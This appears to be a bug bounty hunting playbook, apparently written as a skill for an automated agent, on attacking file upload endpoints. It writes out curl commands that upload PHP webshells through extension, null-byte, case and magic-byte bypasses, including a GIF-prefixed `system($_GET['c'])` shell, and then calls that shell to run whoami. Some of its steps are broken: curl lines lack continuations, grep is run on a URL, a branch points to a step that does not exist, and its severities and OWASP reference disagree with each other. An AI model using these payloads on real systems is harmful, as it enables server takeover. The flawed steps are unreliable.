---
name: hunt-file-upload
description: "Hunt file upload vulnerabilities — RCE via webshell, XSS via SVG/HTML, SSRF via XXE in DOCX, path traversal via filename. Bypass 10 techniques: double extension, magic bytes spoofing, null byte, case variants, .htaccess upload, SVG script, HTML/SVG XSS, DOCX XXE, ZIP slip, polyglot files. Detect any /upload, /avatar, /profile-picture, /attachment, /import endpoint. Test PHP/JSP/ASPX shells, SVG XSS, DOCX XXE, archive traversal. Validate RCE with whoami output, XSS with reflected execution. Real paid examples."
sources: hackerone_public, cve_database, owasp, public_research
report_count: 5
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "file upload endpoints: /upload, /avatar, /profile-picture, /attachment, /import"
        
  - "bypass techniques observed: double extension, magic bytes prefix, null byte, case variants"
        
  - "payload types: PHP/JSP/ASPX shells, SVG with script, DOCX with XXE, archive with traversal"
requires:
  - "target serves file upload functionality with server-side processing"
skip_if:
  - "target has no file upload endpoints"
  - "strict whitelist enforcement with proper magic byte validation"
related_skills:
  hunt-rce: "file upload is primary RCE vector on PHP/JSP/ASPX stacks"
  hunt-xss: "uploaded SVG/HTML files create stored XSS opportunities"
  hunt-xxe: "DOCX/XLSX/ZIP uploads enable XXE attacks"
  hunt-ssrf: "ImageMagick/ffmpeg process uploaded files remotely"

## GRAPH

### 1. IDENTIFY_UPLOAD_ENDPOINT
type: probe
action: "Discover file upload endpoints via directory brute force and spider"
run: |
  # Find upload endpoints
  gobuster dir -u https://$TARGET/ -x php,html,json,js -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
  # Look for upload-related paths
  grep -R "upload\|avatar\|profile" https://$TARGET/
pass: "found /upload, /avatar, or similar endpoint" → 2. TEST_BYPASS
fail: "no upload endpoints discovered" → 5. NOT_VULNERABLE
note: "Focus on POST endpoints accepting multipart/form-data"

### 2. TEST_BYPASS
type: detect
action: "Test 10 bypass techniques against upload validation"
run: |
  # Extension bypass
  curl -X POST "https://$TARGET/upload" \
    -F "file=@/tmp/shell.php" -F "file=@/tmp/shell.php.jpg"
    -H "Content-Type: multipart/form-data"
  # Null byte
  curl -X POST "https://$TARGET/upload" \
    -F "file=@/tmp/shell.php\0.jpg"
    -H "Content-Type: multipart/form-data"
  # Case variants
  curl -X POST "https://$TARGET/upload" \
    -F "file=@/tmp/shell.phtml" -F "file=@/tmp/shell.Php"
  # Magic bytes prefix
  echo "GIF89a;<?php system($_GET['c']);?>" > /tmp/polyglot.jpg
  curl -X POST "https://$TARGET/upload" -F "file=@/tmp/polyglot.jpg"
pass: "upload succeeds with shell payload" → 3. VERIFY_EXECUTION
fail: "all bypass attempts rejected" → 5. NOT_VULNERABLE
note: "Success indicates validation only checks extension, not content"

### 3. VERIFY_EXECUTION
type: probe
action: "Confirm actual code execution via uploaded shell"
run: |
  curl -s "https://$TARGET/uploads/shell.phtml?c=whoami" | grep -v "<"
  # Test file inclusion if direct execution fails
  curl -s "https://$TARGET/uploads/shell.phtml" | grep -E "whoami|id|pwd"
pass: "whoami/id/pwd output returned" → 4. WRITE_FINDING
fail: "no output or error" → 5. TEST_STORED_XSS
note: "Direct execution preferred; file inclusion fallback if configured"

### 4. WRITE_FINDING
type: report
severity: High
 title: "File Upload RCE — {endpoint} via {bypass}"
 evidence:
  - "curl POST with bypass payload and successful upload response"
  - "whoami output from uploaded shell execution"
  - "uploaded file path from response body"
note: "Critical severity for RCE, High for XSS, Medium for SSRF"

### 5. NOT_VULNERABLE
type: report
severity: none
action: "Upload endpoint exists but no bypass found. Document validation controls."

## VALIDATION

Before reporting, confirm ALL three:
1. File successfully uploaded and accessible at predictable URL (e.g., /uploads/filename.ext)
2. Actual code execution or XSS occurs when accessing the uploaded file
3. Payload matches one of the 10 bypass techniques and bypasses stated validation

False positives:
- Upload succeeds but file stored with random name and not served (write-only blob)
- Bypass works only for unauthenticated uploads (authenticated context required for finding)
- Validation bypass without actual exploitation (requires follow-up testing)

## CHAINS

| From this finding | Chain to | Combined impact |
|---|---|---|
| RCE via uploaded PHP shell | hunt-rce | Direct remote code execution |
| XSS via uploaded SVG | hunt-xss | Stored XSS leading to session hijack |
| SSRF via uploaded SVG/MVG | hunt-ssrf | AWS IMDS credential theft |
| XXE via uploaded DOCX | hunt-xxe | Blind OOB file read, config exfil |
| Path traversal in archive | security-arsenal | Arbitrary file read/write |

## REFERENCES
- OWASP Top 10: A1:2021 – Broken Access Control (File Upload)
- OWASP File Upload Security Guide
- HackerOne File Upload Bounty Reports
- CVE-2023-4863 (WebP/AVIF overflow)
- ImageMagick CVE-2016-3714 (SSRF family)
- "The Art of File Upload Exploitation" (Pentest Laboratories)